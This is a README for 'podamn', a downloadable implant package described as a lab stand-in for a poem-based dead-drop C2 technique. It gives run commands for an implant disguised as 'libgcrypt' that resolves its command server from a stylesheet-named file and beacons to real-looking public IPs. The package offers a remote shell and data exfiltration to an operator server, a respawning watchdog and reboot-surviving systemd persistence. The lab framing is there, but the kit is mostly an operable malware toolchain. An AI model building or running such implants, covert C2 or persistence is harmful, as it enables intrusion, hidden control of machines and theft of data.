# podamn — PoeLLM implant (Kali test package)

> **Training / lab artifact.** This is the **safe stand-in implant** from a
> controlled PoeLLM dead-drop lab. It exists so the technique can be run,
> studied, and detected. It is **not** functional crimeware: there is **no real
> miner** (a SHA-256 CPU burn stands in) and **no external egress** — it only
> ever talks to the C2 address it resolves from the published dead-drop poem.
>
> Run it **only inside a VM you own**. Do not point it at systems you don't
> control.

## Quick start (Kali)

```bash
git clone https://github.com/jestermoon01/podamn.git
cd podamn
chmod +x libgcrypt run-in-kali.sh pull-exfil.sh
./run-in-kali.sh resolve      # -> 92.119.165.74 fresh
./run-in-kali.sh              # full loop: local dead drop + beacon every 5s
./run-in-kali.sh rotate glass # one word -> C2 92.119.165.201 (binary unchanged)
```

`run-in-kali.sh` aliases the resolved C2 (`92.119.165.74`) onto `lo`, starts a
local dead drop + companion C2, then runs the implant — so the whole chain works
offline.

## Background & persistence

```bash
./run-in-kali.sh bg     # detach everything (watchdog respawns the implant if killed)
./run-in-kali.sh status # show what's running
./run-in-kali.sh stop   # stop it all

sudo ./persist.sh install   # systemd unit, Restart=always (survives kill + reboot)
sudo ./persist.sh uninstall
```

Details in `README-KALI.md`.

## Retrieve what was exfiltrated

The C2 saves every exfil as `exfil-<ts>.tgz` **in the package folder**. Pull it
out of the VM:

```bash
./pull-exfil.sh          # unpack the newest archive -> ./received/
./pull-exfil.sh serve    # serve ./received/ over HTTP to download from the host
```

## Point it at a C2 on your Windows host (bridged VM)

Run `c2-host\c2_host.py` on the host and give the host the resolved C2 address
(`c2-host\setup-address.cmd`, UAC). Then, in Kali:

```bash
./run-in-kali.sh host 192.168.1.6   # route the resolved C2 to the host instead of lo
```

The implant's beacons/shell/exfil then arrive on the host (`received\`, `c2.log`,
browsable at `http://192.168.1.6:8080/`).

## Contents

| File | What it is |
| --- | --- |
| `libgcrypt` | **The executable** — single-file Linux x86-64 ELF (PyInstaller onefile). |
| `libgcrypt.py` | The same implant as readable Python source. |
| `resolver.py` | The dead-drop resolver (poem → 4 words → 4 bytes → C2 IP). |
| `dash.css` | The published dead-drop poem. |
| `dropbox_server.py` | Serves `dash.css` on `127.0.0.1:8081`. |
| `c2_server.py` | Operator side: beacon (3778), shell (5001), update (5002), exfil (9999). |
| `run-in-kali.sh` | Runner: `fg` (default), `bg`, `supervise`, `host <ip>`, `stop`, `status`, `resolve`, `rotate`. |
| `watchdog.sh` | Respawn loop used by `bg` (relaunches the implant 2 s after it dies). |
| `persist.sh` | Install/uninstall a systemd unit (`Restart=always`, survives reboot). |
| `pull-exfil.sh` | Pull what the C2 exfiltrated out of Kali (unpack the newest `exfil-*.tgz`, or serve `received/` over HTTP). |
| `build-libgcrypt.sh` | Rebuild the ELF natively in Kali. |
| `README-KALI.md` | Full package instructions. |

## How it works (four lines)

The implant fetches a public "stylesheet" (`dash.css`, a poem) → four fixed
anchors locate four words → each word is looked up in a hardcoded word→byte
dictionary → the four bytes, read in the order **anchor 3, 4, 1, 2**, form the
C2 IPv4 (`driver`/`diode`/`decryption`/`string` → `92.119.165.74`). Rotating the
C2 is a one-word edit in a public file; the binary never changes.

## Safety

* No root needed except the `ip addr add` line in `run-in-kali.sh`.
* No external network calls — only to the address resolved from `dash.css`.
* Everything writes under `$HOME`; exfil archives land in the package folder.

See `README-KALI.md` for the full instructions, single-feature commands, and how
to rotate the C2.
